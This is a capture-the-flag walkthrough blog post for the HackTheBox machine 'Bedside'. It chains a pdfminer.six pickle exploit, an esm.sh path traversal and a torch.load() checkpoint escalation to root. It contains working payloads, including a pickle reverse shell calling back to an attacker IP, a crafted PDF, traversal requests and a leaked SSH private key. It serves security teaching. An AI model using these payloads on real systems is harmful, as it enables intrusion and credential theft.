<%
	meta("../../meta.json")
	meta()
	const path = require('path');
	require(path.resolve(path.dirname(inputPath), "../../_partials/hljs-terminal.js"));
	url = url + "/posts/" + path.basename(path.dirname(outputPath)) + "/";
	const _allPosts = metas("../../posts").filter(p => p.meta.published && p.meta.listed !== false);
	_allPosts.sort((a, b) => b.meta.date.localeCompare(a.meta.date));
	const _mySlug = path.basename(path.dirname(outputPath));
	const _myIdx = _allPosts.findIndex(p => p.directory === _mySlug);
	const prevPost = _myIdx < _allPosts.length - 1 ? _allPosts[_myIdx + 1] : null;
	const nextPost = _myIdx > 0 ? _allPosts[_myIdx - 1] : null;
%>
<%= render("../../_partials/post-header.html", { title, image, url, description, caption, date, tags, reading_time }) %>

Bedside is a Medium Linux box, and the thing that makes it interesting isn't any single bug, it's that two completely unrelated deserialization bugs end up sharing one Docker volume. A research portal processes uploaded PDFs with pdfminer.six, and a crafted font name is enough to make its CMap loader unpickle a file I control, which gives a shell inside a container, not on the host. That container can see an internal dev server on the Docker bridge that the outside world can't, and that server has its own, completely separate path-traversal bug that reads files off the real host from inside the container's view of the network. That leaks a developer's SSH key, worth a user flag. The privilege escalation is a third bug again: a PyTorch trainer with passwordless sudo that deserializes a checkpoint file with `torch.load()`, and the checkpoint lives in a directory the first foothold can write to. None of the three bugs talk to each other directly. The box works because the same shared `/datastore` volume is reachable from both sides.

## Recon

### TCP Port Scan

```terminal
❯ nmap -Pn -sT -p- --min-rate 1500 -oN full-tcp.txt 10.129.248.191
```

A full TCP sweep across all 65535 ports, skipping host discovery since HTB targets routinely drop ICMP, confirms only two ports are open.

### Service and Version Scan

```terminal
❯ nmap -Pn -sCV -p22,80 -oN sCV.txt 10.129.248.191
```

```plain text
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68
|_http-title: Did not follow redirect to http://bedside.htb/
|_http-server-header: Apache/2.4.68 (Debian)
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

There's a redirect to `bedside.htb` on port 80, so that goes in `/etc/hosts` before anything else.

*Gotcha: HTB resets a machine's IP on reset. This box got reassigned to the same address twice over the engagement after a mid-session reset, which is a reminder to re-check the IP before assuming a scan or a stale shell has gone stale for some other reason.*

## Vhost Enumeration

### Homepage Fetch

```terminal
❯ curl -s --resolve bedside.htb:80:10.129.248.191 http://bedside.htb/ -o homepage.html -D homepage_headers.txt
```

```plain text
HTTP/1.1 200 OK
Date: Sun, 29 Nov 2026 07:29:08 GMT
Server: Apache/2.4.68 (Debian)
Vary: Accept-Encoding
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8
```

<img width="876" height="759" src="media/site-homepage.webp" alt="Bedside Clinic marketing homepage, AI-assisted heart health" loading="lazy">

The site is a marketing page for a cardiology clinic, "Pioneering Heart Health with Advanced AI and Compassionate Care." That AI framing isn't flavor text, it's a direct pointer at the privilege escalation later on.

### Subdomain Brute Force

```terminal
❯ ffuf -u http://10.129.248.191/ -H "Host: FUZZ.bedside.htb" \
    -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
    -mc all -of json -o ffuf_vhost.json -s
```

I'll match every status code (`-mc all`) since the real signal here is response size, not status; a name-based vhost setup makes every unmatched name fall through to the default site with a 301.

```plain text
301  19900   (default vhost redirect baseline)
400      2   (noise)
200      1   -> FUZZ=research  (3152 bytes)
```

One name stands out: `research`.

### research.bedside.htb Homepage

```terminal
❯ curl -s --resolve research.bedside.htb:80:10.129.248.191 http://research.bedside.htb/ -o research_homepage.html -D research_headers.txt
```

```plain text
HTTP/1.1 200 OK
Date: Sun, 29 Nov 2026 07:31:09 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: pdfminer.six
Vary: Accept-Encoding
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8
```

The response headers show an `X-Powered-By: pdfminer.six` header on top of the usual Apache banner. Whatever this portal accepts, it gets processed server-side with pdfminer.six.

<img width="912" height="737" src="media/upload-portal.webp" alt="Bedside Clinic research staff PDF upload portal" loading="lazy">

A staff-only research portal, with a plain upload form and a notice listing accepted formats.

## The Upload Portal

### Baseline Upload

```terminal
❯ echo "%PDF-1.4 test" > /tmp/t.pdf
❯ curl -s --resolve research.bedside.htb:80:10.129.248.191 -F "uploadFile=@/tmp/t.pdf" http://research.bedside.htb/
```

```plain text
File uploaded successfully: t.pdf
```

A genuine PDF uploads without complaint.

### Disallowed File Type

```terminal
❯ cp /etc/hostname /tmp/hostname_test
❯ curl -s --resolve research.bedside.htb:80:10.129.248.191 -F "uploadFile=@/tmp/hostname_test" http://research.bedside.htb/
```

```plain text
Invalid file type. Allowed: jpeg, jpg, png, bmp, tiff, dcm, pdf, gz, zip
```

The error lists two extensions the page's own notice doesn't mention: `gz` and `zip`.

### Symlink-in-Archive Attempt

```terminal
❯ ln -sf /etc/passwd /tmp/link_passwd
❯ tar -czvf /tmp/slip.tar.gz -C /tmp link_passwd
❯ curl -s --resolve research.bedside.htb:80:10.129.248.191 -F "uploadFile=@/tmp/slip.tar.gz" http://research.bedside.htb/
❯ curl -s -o /dev/null -w "%{http_code}\n" --resolve research.bedside.htb:80:10.129.248.191 http://research.bedside.htb/uploads/link_passwd
❯ curl -s -o /dev/null -w "%{http_code}\n" --resolve research.bedside.htb:80:10.129.248.191 http://research.bedside.htb/uploads/slip.tar.gz
```

```plain text
File uploaded successfully: slip.tar.gz
404
200
```

The tarball uploads and is servable, but the symlinked file inside it is never extracted server-side. It's stored as one opaque archive, so this particular idea is a dead end.

*Gotcha: it's tempting to assume an allowed `gz`/`zip` extension means server-side extraction somewhere, and go hunting for a Zip Slip or symlink-follow bug. Here the archive is just stored as a file like any other upload; the extension allowlist is about to matter for a completely different reason.*

### MIME-Mismatch Check

A file that's genuinely gzip-formatted uploads fine even with a `.pickle.gz` name, since its real magic bytes match. A plaintext file given the same extension doesn't:

```terminal
❯ echo "plaintext not actually gzip" > /tmp/x2.pickle.gz
❯ curl -s --resolve research.bedside.htb:80:10.129.248.191 -F "uploadFile=@/tmp/x2.pickle.gz" http://research.bedside.htb/
```

```plain text
MIME type mismatch. Unable to upload file to destination /var/www/research.bedside.htb/uploads
```

That error message is worth more than the MIME check it's reporting on: it leaks the full path of the uploads directory, `/var/www/research.bedside.htb/uploads`.

## Shell as datawrangler in a container

### CVE-2025-64512

> **pdfminer.six**: Community maintained fork of pdfminer — we fathom PDF.
>
> **CVE-2025-64512 (NVD)**: Pdfminer.six is a community maintained fork of the original PDFMiner, a tool for extracting information from PDF documents. Prior to version 20251107, pdfminer.six will execute arbitrary code from a malicious pickle file if provided with a malicious PDF file. The `CMapDB._load_data()` function in pdfminer.six uses `pickle.loads()` to deserialize pickle files. These pickle files are supposed to be part of the pdfminer.six distribution stored in the `cmap/` directory, but a malicious PDF can specify an alternative directory and filename as long as the filename ends in `.pickle.gz`. A malicious, zipped pickle file can then contain code which will automatically execute when the PDF is processed. Version 20251107 fixes the issue.

The research portal's own `X-Powered-By` header had already named pdfminer.six, and the two pieces line up exactly: the MIME-mismatch error leaked a directory I can write to (`/var/www/research.bedside.htb/uploads`), and this CVE needs an attacker-writable path ending in `.pickle.gz`.

*Gotcha: the PDF/pickle polyglot generator used here (`CVE-2025-64512.py`) was cloned from the public PoC repo [github.com/luigigubello/CVE-2025-64512-Polyglot-PoC](https://github.com/luigigubello/CVE-2025-64512-Polyglot-PoC) and adapted rather than written from scratch, but its logic was independently checked against pdfminer.six's own `cmapdb.py` source before trusting it against the real target.*

### Generate Pickle Payload

A pickle whose `__reduce__` runs a bash reverse shell when deserialized:

```python
import pickle, gzip

class EvilPayload:
    def __reduce__(self):
        code = "bash -c 'bash -i >& /dev/tcp/10.10.15.210/4444 0>&1'"
        return (__import__("os").system, (code,))

with gzip.open("malicious.pickle.gz", "wb") as f:
    pickle.dump(EvilPayload(), f)
print("wrote malicious.pickle.gz")
```

`__reduce__` is called automatically by `pickle.loads()`, not on creation, so writing this file to disk doesn't execute anything yet. The tuple it returns, `(os.system, (code,))`, tells `pickle.loads()` to call `os.system(code)` once it's unpickled.

### Generate PDF

The `/Encoding` value is the actual payload. pdfminer.six treats it as a CMap name and appends `.pickle.gz` to it itself, so the value has to omit that suffix to land on the real uploaded file rather than a doubled `malicious.pickle.gz.pickle.gz`. Forward slashes and dots are hex-escaped (`#2F`, `#2E`) per PDF name syntax:

```plain text
%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj

2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj

3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj

4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(Trigger PDF) Tj
ET
endstream
endobj

5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /MaliciousFont-Identity-H
/Encoding /#2Fvar#2Fwww#2Fresearch#2Ebedside#2Ehtb#2Fuploads#2Fmalicious
/DescendantFonts [6 0 R]
>>
endobj

6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /MaliciousFont
/CIDSystemInfo
<<
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj

7 0 obj
<<
/Type /FontDescriptor
/FontName /MaliciousFont
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj

xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF
```

### Upload

The pickle has to be in place before the PDF is processed, so it goes up first, then the PDF, with a listener already running:

```terminal
❯ curl -s --resolve research.bedside.htb:80:10.129.248.191 -F "uploadFile=@malicious.pickle.gz" http://research.bedside.htb/
❯ curl -s --resolve research.bedside.htb:80:10.129.248.191 -F "uploadFile=@trigger.pdf" http://research.bedside.htb/
```

`pdf_watcher.py`, running as PID 1 in the `data-wrangler` container, polls the uploads directory every 30 seconds for `*.pdf` files and runs `pdf2txt.py` against each one. Within that window, the listener catches a shell:

```plain text
❯ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.15.210] from (UNKNOWN) [10.129.248.191] 47092
datawrangler@data-wrangler:/app$
```

## Shell as developer

### Container

A `.dockerenv` file at the system root confirms this is a container, not the host:

```plain text
datawrangler@data-wrangler:/$ ls -la /
total 72
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 .
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 ..
-rwxr-xr-x   1 root         root       0 Nov 11  2025 .dockerenv
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 app
lrwxrwxrwx   1 root         root       7 Aug 24  2025 bin -> usr/bin
drwxrwx---   8 datawrangler dataops 4096 Dec  5 17:15 datastore
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 home
drwxrwxrwt   1 root         root    4096 Jul 13 13:00 tmp
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 usr
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 var
```

That `datastore` directory, owned by `datawrangler:dataops`, is the thread that ties this foothold to the privilege escalation later. `ip`, `ss`, `netstat`, `ping`, `wget`, and `nc` are all missing from this container, which is exactly why `/proc/net/tcp` and `/proc/net/route` get used below in place of the normal tools.

```plain text
datawrangler@data-wrangler:/app$ whoami; id
datawrangler
uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

`sudo` itself isn't even installed in this container, and `datawrangler` is the only user besides `root` with a real shell configured in `/etc/passwd`.

### Internal Network Recon

```terminal
datawrangler@data-wrangler:/app$ cat /proc/net/route
```

```plain text
Iface	Destination	Gateway 	Flags	RefCnt	Use	Metric	Mask		MTU	Window	IRTT
eth0	00000000	0100810A	0003	0	0	0	00000000	0	0	0
eth0	0000810A	00000000	0001	0	0	0	0000FFFF	0	0	0
docker0	000011AC	00000000	0001	0	0	0	0000FFFF	0	0	0
```

`ip` isn't available in the container, so `/proc/net/route` stands in for it. It shows a `docker0` route to `172.17.0.0/16`, the standard Docker bridge subnet, meaning this container can reach the host's other side of that bridge.

### Internal Dev Server on TCP 3000

```terminal
datawrangler@data-wrangler:/app$ curl -s http://172.17.0.1:3000/
```

`172.17.0.1` is the Docker bridge gateway, the host's own address as seen from inside the container. Port 3000 is the one `nmap` reported as filtered from outside, since it's only bound on the host's Docker-internal interface. Querying it from in here gets past that external block, and returns a "Bedside Clinic - Image Viewer" React app:

<img width="1681" height="270" src="media/esm-sh-console.webp" alt="Browser console log confirming the dev server is built with esm.sh/x" loading="lazy">

The page's own `console.log` call names its build tool directly: `Built with esm.sh/x`.

Without `ss` or `netstat`, `/proc/net/tcp` shows the same listening state — the state column `0A` means `LISTEN`:

```plain text
datawrangler@data-wrangler:/$ cat /proc/net/tcp /proc/net/tcp6 | while read -r _ laddr _ st _; do [ "$st" = 0A ] && printf "%x:%d\n" "0x${laddr%%:*}" "0x${laddr##*:}"; done | sort -u
0:22
0:3000
0:80
100007f:35783
```

Port 3000 is bound on every interface, not just localhost. `curl` confirms it answers identically on `localhost`, `127.0.0.1`, and `172.17.0.1`, all `HTTP 200`.

### esm.sh Path Traversal

```terminal
datawrangler@data-wrangler:/$ curl -s --path-as-is 'http://172.17.0.1:3000/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'
```

```plain text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:991:991:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:990:990:System Message Bus:/nonexistent:/usr/sbin/nologin
sshd:x:989:65534:sshd user:/run/sshd:/usr/sbin/nologin
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
_laurel:x:987:987::/var/log/laurel:/bin/false
polkitd:x:986:986:User for polkitd:/:/usr/sbin/nologin
```

> **esm.sh**: A no-build JavaScript CDN for modern web development.
>
> **CVE-2025-59341 / GHSA-49pv-gwxp-532r**: A Local File Inclusion (LFI) issue was identified in the esm.sh service URL handling. An attacker could craft a request that causes the server to read and return files from the host filesystem (or other unintended file sources).

This is the second, completely separate deserialization-adjacent bug on the box, and it has nothing to do with pdfminer.six. esm.sh's dev server has had several path-traversal CVEs; this one lets `%2e%2e`-style sequences through where a literal `../` would get normalized away by the time the server sees it, so `--path-as-is` stops `curl` from cleaning up the path client-side before sending it.

*Gotcha: the `/etc/passwd` result here is a file on the real `bedside` host, not the `data-wrangler` container's own `/etc/passwd` (which is what the earlier `ls -la /` and container checks already showed). The dev server on 172.17.0.1:3000 is a host process, not something running inside this container, so its traversal reads the host's filesystem even though the request was fired from inside the container's network namespace. It's easy to misread this output as "yet another view of the box I already have a shell on" and skip straight past the one new user it introduces: `developer`.*

### developer's SSH Key

```terminal
datawrangler@data-wrangler:/$ curl -s --path-as-is 'http://172.17.0.1:3000/pr/x/y@99/../../../../../../../../../../home/developer/.ssh/id_rsa?raw=1&module=1'
```

```plain text
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
```

A full OpenSSH ed25519 private key, comment `developer@bedside`. Despite the `id_rsa` filename it isn't RSA; that filename is just the conventional default, nothing about the key format itself.

## SSH as developer

```terminal
❯ chmod 600 developer_id_rsa
❯ ssh -i developer_id_rsa developer@10.129.248.191
```

```plain text
uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)
74e2ce79c5aca66d1e4bf320b6******
```

**USER FLAG: `74e2ce79c5aca66d1e4bf320b6******`**

### sudo -l

```terminal
developer@bedside:~$ sudo -l
```

```plain text
Matching Defaults entries for developer on bedside:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

`developer` can run one script as any user, without a password.

## Shell as root

### bedside_trainer.py

```terminal
developer@bedside:~$ cat /opt/trainer/bedside_trainer.py
```

```python
latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)

if latest_ckpt:
    loader = CheckpointLoader(
        load_path=str(latest_ckpt),
        load_dict={"model": model, "optimizer": optimizer}
    )
    loader(engine)  # <- torch.load() is called here
```

The script trains a MONAI model on files from `/datastore/processed`. If a checkpoint already exists in `/datastore/checkpoints`, it loads the newest one by mtime through MONAI's `CheckpointLoader`, which calls `torch.load()` underneath, before any training happens.

### The Vulnerability

A `.pt` file is a pickle, and `torch.load()` on an attacker-controlled path with no `weights_only=True` is the same deserialization primitive as the foothold, just a different library calling `pickle.loads()` on my behalf. `torch` isn't installed anywhere I have a shell, but a new-style `.pt` file is just a ZIP containing `archive/data.pkl` and `archive/version`, which plain `pickle` and `zipfile` can build directly, no `torch` import needed:

```python
import pickle, zipfile, os

class RCE:
    def __reduce__(self):
        return (os.system, (cmd,))

with zipfile.ZipFile(out, "w", zipfile.ZIP_STORED) as zf:
    zf.writestr("archive/data.pkl", pickle.dumps(RCE(), protocol=2))
    zf.writestr("archive/version", "3\n")
```

The trainer also needs at least one valid image in `/datastore/processed` to build a model before it'll even reach the checkpoint-loading code, so a minimal PNG was hand-built with `struct` and `zlib`, no Pillow needed either.

*Gotcha: `/datastore` is the shared volume mounted in both the `data-wrangler` container as `datawrangler:dataops` and on the host where the trainer runs as root. Nothing in either foothold grants write access to anything the trainer directly trusts as code; what gets exploited is that the trainer's own `CheckpointLoader` trusts the newest file in a directory the lower-privileged side can already write to. The two footholds never interact directly. They only have to agree on one shared directory.*

### Verification

A safe test payload first, before the real one: stage a checkpoint whose pickle just writes an id string to a file, serve it from a local HTTP server, and pull it into the checkpoints directory from the container shell, then trigger the trainer from the developer SSH session:

```terminal
# cleared junk .txt files first, re-seeded a valid PNG, staged the test checkpoint
datawrangler@data-wrangler:/app$ curl -s -o /datastore/checkpoints/checkpoint_epoch_9999.pt http://10.10.16.135:8001/test.pt
# then, from the developer SSH session:
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

```plain text
2026-11-29 10:30:56,413 | INFO | Found checkpoint /datastore/checkpoints/checkpoint_epoch_9999.pt, loading with CheckpointLoader (callable mode)...
Traceback (most recent call last):
  File "/opt/trainer/bedside_trainer.py", line 276, in <module>
    main()
  File "/opt/trainer/bedside_trainer.py", line 227, in main
    loader(engine)  # invoke the handler directly
  File "/usr/local/lib/python3.13/dist-packages/monai/handlers/checkpoint_loader.py", line 146, in __call__
    Checkpoint.load_objects(to_load=self.load_dict, checkpoint=checkpoint, strict=self.strict)
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 599, in load_objects
    raise TypeError(f"Argument checkpoint should be a string or a dictionary, but given {type(checkpoint)}")
TypeError: Argument checkpoint should be a string or a dictionary, but given <class 'int'>
```

It crashes right after loading the checkpoint, not before. The crash is just `os.system()`'s return value (an `int`) failing MONAI's own type check on what a checkpoint should look like; by the point that check runs, the payload has already executed:

```plain text
uid=0(root) gid=0(root) groups=0(root)
```

*Gotcha: that traceback looks like a failed exploit at first glance; the stack trace is all MONAI internals complaining about a type mismatch, with nothing in it that looks like proof of code execution. The tell is the ordering: `CheckpointLoader.__call__` had already finished calling `torch.load()` and handed its return value onward before anything raised, so the crash is strictly after the deserialization, not instead of it.*

### Root Flag

The real payload runs the same way as the verification run, with `__reduce__` running one command as root instead of writing a test id, since the trainer always loads the checkpoint before training starts:

```plain text
cp /root/root.txt /datastore/staging/root_flag.txt && chmod 644 /datastore/staging/root_flag.txt
```

`/datastore/checkpoints`, `/datastore/processed`, and `/datastore/staging` get cleared, the valid PNG and the real checkpoint go back up, and the trainer gets triggered the same way as the verification run. The copied flag lands back in the shared staging directory, readable from the container shell:

```plain text
datawrangler@data-wrangler:/app$ cat /datastore/staging/root_flag.txt
a5d2395a47a96e10441d323f85******
```

**ROOT FLAG: `a5d2395a47a96e10441d323f85******`**

<img width="773" height="484" src="media/htb-solved.webp" alt="HTB Bedside machine marked as solved and retired" loading="lazy">

## Takeaways

- Two unrelated deserialization bugs, `pdfminer.six`'s pickle CMap loader and PyTorch's `torch.load()`, don't need to be chained through any clever technique to both matter on the same box, they just need to end up pointed at the same writable directory.
- A container's network namespace can reach a host-only service that `nmap` never saw from outside; the box's one filtered port only looked closed because it was bound to a Docker-internal interface, not because it wasn't there.
- A path traversal served from inside a container doesn't necessarily read the container's own filesystem. When the vulnerable process is actually running on the host, as the dev server here was, the traversal reads the host, which is easy to miss if the earlier container checks are still fresh in mind.
- A file extension allowlist and a MIME-type check are two different gates, and a MIME-mismatch error message is free recon: it had no reason to include a server-side filesystem path, but it did.
- "No safety flag on deserialization" isn't just a `pickle.loads()` problem. Any library built on top of it, here MONAI's checkpoint loader calling `torch.load()`, inherits the exact same primitive, and NOPASSWD sudo on a trainer script is really NOPASSWD sudo on whatever file it's told to deserialize.

<%= render("../../_partials/post-footer.html", { url, title, tags, prevPost, nextPost }) %>
